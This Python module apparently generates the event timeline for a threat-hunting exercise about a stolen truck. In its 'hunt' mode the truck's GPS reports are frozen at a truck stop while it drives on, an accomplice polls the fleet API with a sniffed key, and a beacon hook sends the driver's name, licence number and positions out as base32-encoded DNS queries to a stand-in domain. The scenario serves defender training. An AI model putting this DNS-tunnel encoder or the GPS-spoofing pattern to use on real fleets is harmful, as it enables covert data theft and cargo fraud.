"""Builds the full, deterministic event timeline for a capture.

The timeline is a sorted list of Events. Each one is something a host does
on the network at a simulated time (an ELD POSTing a GPS fix, a DNS lookup, a
TLS check-in, ...). device_client.py replays the list against the live
servers, so the timeline here *is* the storyline.

Two modes:
  baseline - three trucks doing a normal evening of work (no artifacts)
  hunt     - same evening, but T-103 is stolen with the driver's help and
             the traffic contains the planted artifacts (see docs/scenario.md)

Run `python -m eld_hunt.scenario hunt` to print the timeline without
sending anything.
"""

import base64
import json
import random
import sys
from dataclasses import dataclass, field
from datetime import datetime, timedelta, timezone

from . import config
from .fleet import (PLACE_NAMES, PLACES, TRUCKS, bearing_deg, haversine_mi, lerp, route)

CST = timezone(timedelta(hours=-6), "CST")
DAY = (2026, 11, 12)
TICK = timedelta(minutes=1)
FIX_EVERY_MOVING = timedelta(minutes=5)
FIX_EVERY_PARKED = timedelta(minutes=30)
DNS_REFRESH = timedelta(hours=3)


def local(h, m=0, next_day=False):
    d = datetime(*DAY, h, m, tzinfo=CST)
    return d + timedelta(days=1) if next_day else d


def iso(t):
    return t.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


@dataclass
class Event:
    t: datetime
    actor: str          # "T-101".."T-103", "T-103-TABLET", "ACCOMPLICE"
    kind: str           # dns_lookup | post | exfil | accomplice_get | tls_checkin
    data: dict = field(default_factory=dict)


class TruckSim:
    """Minute-by-minute physics + ELD reporting for one truck."""

    def __init__(self, vehicle_id, t0, start_place, events, seed):
        self.truck = TRUCKS[vehicle_id]
        self.vid = vehicle_id
        self.did = self.truck.driver.driver_id
        self.t = t0
        self.pos = PLACES[start_place]
        self.odo = self.truck.start_odometer_mi
        self.engine_hours = self.truck.start_engine_hours
        self.fuel = self.truck.start_fuel_pct
        self.engine_on = False
        self.speed = 0.0
        self.heading = 0.0
        self.next_fix = t0
        self.hos_seq = 0
        self.last_dns = None
        self.spoof_point = None     # when set, GPS reports this point instead of the truth
        self.hooks = []             # callables run every tick (used for exfil beacons)
        self.events = events
        self.rng = random.Random(seed)

    # ----------------------------------------------------------- emitting
    def _emit(self, kind, **data):
        self.events.append(Event(self.t, self.vid, kind, data))

    def _post(self, path, body):
        if self.last_dns is None or self.t - self.last_dns >= DNS_REFRESH:
            self._emit("dns_lookup", name=config.TSP_API_HOST)
            self.last_dns = self.t
        self._emit("post", path=path, body=body)

    def _stamp(self):
        # Devices stamp records with seconds; keep it deterministic.
        return iso(self.t + timedelta(seconds=self.rng.randint(0, 40)))

    def reported_pos(self):
        if self.spoof_point is None:
            return self.pos
        j = lambda: self.rng.uniform(-0.00003, 0.00003)
        return (self.spoof_point[0] + j(), self.spoof_point[1] + j())

    def _loc(self, pos=None):
        lat, lon = pos or self.reported_pos()
        return {"latitude": round(lat, 5), "longitude": round(lon, 5)}

    def _location_fix(self):
        self._post("/v1/vehicle_locations", {
            "source_vehicle_id": self.vid,
            "source_driver_id": self.did,
            "occurred_at": self._stamp(),
            "location": self._loc(),
            "speed_mph": round(self.speed),
            "heading_deg": round(self.heading) if self.speed else 0,
            "odometer_mi": round(self.odo, 1),
            "engine_hours": round(self.engine_hours, 2),
            "fuel_level_pct": round(self.fuel, 1),
        })

    # ------------------------------------------------------------ actions
    def engine(self, status):
        self.engine_on = status == "ON"
        self._post("/v1/engine_statuses", {
            "source_vehicle_id": self.vid,
            "source_driver_id": self.did,
            "occurred_at": self._stamp(),
            "engine_status": status,
            "location": self._loc(),
            "odometer_mi": round(self.odo, 1),
            "engine_hours": round(self.engine_hours, 2),
        })
        self.next_fix = self.t + TICK   # report position right after an engine change

    def hos(self, duty_status, place_key=None, note=None):
        self.hos_seq += 1
        body = {
            "source_driver_id": self.did,
            "source_vehicle_id": self.vid,
            "occurred_at": self._stamp(),
            "duty_status_code": duty_status,   # OFF_DUTY | SLEEPER | DRIVING | ON_DUTY
            "event_type_code": "DUTY_STATUS_CHANGE",
            "log_origin_code": "AUTO" if duty_status == "DRIVING" else "DRIVER",
            "time_zone_code": "America/Chicago",
            "hos_ruleset_code": "USA_PROPERTY_70_8",
            "location_name": PLACE_NAMES.get(place_key, "En route"),
            "location": self._loc(),
            "odometer_mi": round(self.odo, 1),
            "engine_hours": round(self.engine_hours, 2),
            "sequence": self.hos_seq,
        }
        if note:
            body["annotation"] = note
        self._post("/v1/hos_events", body)

    def _tick(self):
        self.t += TICK
        if self.engine_on:
            self.engine_hours += 1 / 60
        if self.t >= self.next_fix:
            self._location_fix()
            self.next_fix = self.t + (FIX_EVERY_MOVING if self.engine_on else FIX_EVERY_PARKED)
        for hook in self.hooks:
            hook(self)

    def wait(self, minutes):
        self.speed = 0.0
        for _ in range(minutes):
            self._tick()

    def wait_until(self, t):
        self.wait(max(0, int((t - self.t) / TICK)))

    def drive(self, waypoints, cruise_mph=63):
        for target in waypoints:
            while True:
                self.speed = max(52.0, min(69.0, cruise_mph + self.rng.uniform(-5, 5)))
                step = self.speed / 60
                remaining = haversine_mi(self.pos, target)
                self.heading = bearing_deg(self.pos, target)
                if step >= remaining:
                    self.odo += remaining
                    self.fuel -= remaining * 0.1
                    self.pos = target
                    self._tick()
                    break
                self.pos = lerp(self.pos, target, step / remaining)
                self.odo += step
                self.fuel -= step * 0.1
                self._tick()
        self.speed = 0.0


# ------------------------------------------------------------------ exfil
def exfil_qnames(msg_id, payload):
    """Encode a JSON payload as DNS query names: base32 chunks in labels.

    <chunk>.<msg>-<seq>-<total>.x.sync-cdn-telemetry.example
    """
    raw = json.dumps(payload, separators=(",", ":")).encode()
    b32 = base64.b32encode(raw).decode().rstrip("=").lower()
    chunks = [b32[i:i + 52] for i in range(0, len(b32), 52)]
    return [f"{c}.{msg_id:03d}-{i}-{len(chunks)}.x.{config.EXFIL_DOMAIN}"
            for i, c in enumerate(chunks)]


# --------------------------------------------------------------- per truck
def t101(events):
    s = TruckSim("T-101", local(16, 0), "chicago_yard", events, seed=101)
    s.hos("ON_DUTY", "chicago_yard", "Pre-trip inspection")
    s.wait(10); s.engine("ON")
    s.wait(5); s.hos("DRIVING")
    s.drive(route("gary", "lafayette_rest"))
    s.wait(1); s.engine("OFF"); s.hos("OFF_DUTY", "lafayette_rest", "30 min break")
    s.wait(30); s.engine("ON"); s.wait(2); s.hos("DRIVING")
    s.drive(route("indy_dc"))
    s.wait(1); s.engine("OFF"); s.hos("ON_DUTY", "indy_dc", "Unloading")
    s.wait(45); s.hos("OFF_DUTY", "indy_dc")
    s.wait_until(local(3, 30, next_day=True))


def t102(events):
    s = TruckSim("T-102", local(16, 30), "chicago_yard", events, seed=102)
    s.hos("ON_DUTY", "chicago_yard", "Pre-trip inspection")
    s.wait(10); s.engine("ON")
    s.wait(5); s.hos("DRIVING")
    s.drive(route("gary", "kalamazoo"))
    s.wait(1); s.engine("OFF"); s.hos("OFF_DUTY", "kalamazoo", "30 min break")
    s.wait(30); s.engine("ON"); s.wait(2); s.hos("DRIVING")
    s.drive(route("ann_arbor", "detroit_terminal"))
    s.wait(1); s.engine("OFF"); s.hos("ON_DUTY", "detroit_terminal", "Drop and hook")
    s.wait(30); s.hos("SLEEPER", "detroit_terminal")
    s.wait_until(local(3, 30, next_day=True))


def t103(events, hunt):
    s = TruckSim("T-103", local(17, 30), "chicago_yard", events, seed=103)
    s.hos("ON_DUTY", "chicago_yard", "Pre-trip inspection")
    s.wait(10); s.engine("ON")
    s.wait(5); s.hos("DRIVING")
    s.drive(route("joliet", "bloomington", "springfield_il", "litchfield_stop"))
    s.wait(1); s.engine("OFF")
    s.wait(1); s.hos("OFF_DUTY", "litchfield_stop", "Off duty - staying at motel")

    if not hunt:
        s.wait(15); s.hos("SLEEPER", "litchfield_stop")
        s.wait_until(local(3, 30, next_day=True))
        return

    # ---------------- the theft (hunt mode only) ----------------
    truck_stop = PLACES["litchfield_stop"]
    s.wait_until(local(22, 7))
    tablet_checkin(events, s.t, {
        "unit": "T-103", "driver": "D-1003", "status": "ready",
        "msg": "Seal RF-55120 intact. Tracker cover going live. Rolling at 22:10.",
    })

    s.wait_until(local(22, 10))
    s.spoof_point = truck_stop        # GPS now frozen at the truck stop...
    s.engine("ON")                    # ...but the engine bus tells the truth.
    # NOTE: no DRIVING HOS event: the driver's log stays OFF_DUTY all night.

    beacon = {"next": s.t + timedelta(minutes=2), "msg": 1}

    def exfil_hook(sim):
        if sim.spoof_point is None or sim.t < beacon["next"]:
            return
        if beacon["msg"] == 1:
            d = sim.truck.driver
            payload = {"type": "drv", "unit": sim.vid, "driver": d.name,
                       "cdl": f"{d.cdl_state} {d.cdl_number}", "load": sim.truck.load,
                       "seal": "RF-55120", "t": iso(sim.t)}
        else:
            payload = {"type": "pos", "unit": sim.vid, "t": iso(sim.t),
                       "lat": round(sim.pos[0], 4), "lon": round(sim.pos[1], 4),
                       "mph": round(sim.speed)}
        sim._emit("exfil", qnames=exfil_qnames(beacon["msg"], payload), payload=payload)
        beacon["msg"] += 1
        beacon["next"] = sim.t + timedelta(minutes=30)

    s.hooks.append(exfil_hook)

    # Drive the real route. Spoofing stops ~25 mi out of Joplin -> GPS "jump".
    spoof_off_point = lerp(PLACES["springfield_mo"], PLACES["joplin_warehouse"], 0.66)
    s.drive(route("st_louis", "rolla", "springfield_mo") + [spoof_off_point])
    s.spoof_point = None
    s.drive(route("joplin_warehouse"))
    s.hooks.clear()
    s.wait(2); s.engine("OFF")

    s.wait(3)
    tablet_checkin(events, s.t, {
        "unit": "T-103", "driver": "D-1003", "status": "arrived",
        "msg": "At the gate. 26 pallets, seal intact. Unit going dark now.",
    })
    # The ELD is unplugged after this: no more traffic from T-103.


def tablet_checkin(events, t, body):
    events.append(Event(t, "T-103-TABLET", "tls_checkin", {"body": body}))


def accomplice(events):
    """Accomplice laptop polls the TSP API with the sniffed fleet key to
    confirm the cover story (truck still 'parked' at the travel plaza)."""
    for t in (local(22, 25), local(0, 40, True), local(2, 20, True)):
        events.append(Event(t, "ACCOMPLICE", "accomplice_get",
                            {"path": "/v1/vehicle_locations_latest?source_vehicle_id=T-103"}))


def build(mode):
    hunt = mode == "hunt"
    events = []
    t101(events)
    t102(events)
    t103(events, hunt)
    if hunt:
        accomplice(events)
    events.sort(key=lambda e: e.t)   # stable: keeps per-truck order within a minute
    return events


if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "hunt"
    for e in build(mode):
        b = e.data.get("body", {})
        summary = b.get("duty_status_code") or b.get("engine_status") or \
            (f"{b['location']} {b['speed_mph']}mph odo={b['odometer_mi']}" if "speed_mph" in b else "") or \
            e.data.get("name") or e.data.get("path") or e.data.get("payload") or b.get("status", "")
        print(f"{e.t.astimezone(CST):%m-%d %H:%M} {e.actor:13} {e.kind:15} "
              f"{e.data.get('path', '') if e.kind == 'post' else ''} {summary}")
